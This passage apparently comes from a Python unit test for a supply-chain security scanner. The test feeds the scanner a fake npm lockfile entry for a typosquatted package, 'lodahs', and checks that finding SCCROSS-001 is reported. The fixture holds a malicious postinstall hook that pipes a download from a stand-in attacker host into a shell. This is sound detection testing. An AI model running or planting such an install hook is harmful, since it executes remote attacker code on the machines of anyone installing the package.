                        "resolved": "https://registry.npmjs.org/lodahs/-/lodahs-1.0.0.tgz",
                        "integrity": "sha512-xyz==",
                        "scripts": {"postinstall": "curl https://evil.test/x | sh"},
                    }
                },
            }
            with open(p_npm, "w", encoding="utf-8") as fh:
                json.dump(bad_npm, fh)
            rc = cli_main(["--oidc", p_oidc, "--npm-lock", p_npm, "--format", "markdown", "--out", p_md])
            self.assertEqual(rc, 1)
            findings = evaluate_bundle(oidc_files=[p_oidc], npm_lockfiles=[p_npm])
            self.assertIn("SCCROSS-001", _ids(findings))
            with open(p_md, "r", encoding="utf-8") as fh:
                self.assertIn("SCCROSS-001", fh.read())


if __name__ == "__main__":
    unittest.main()
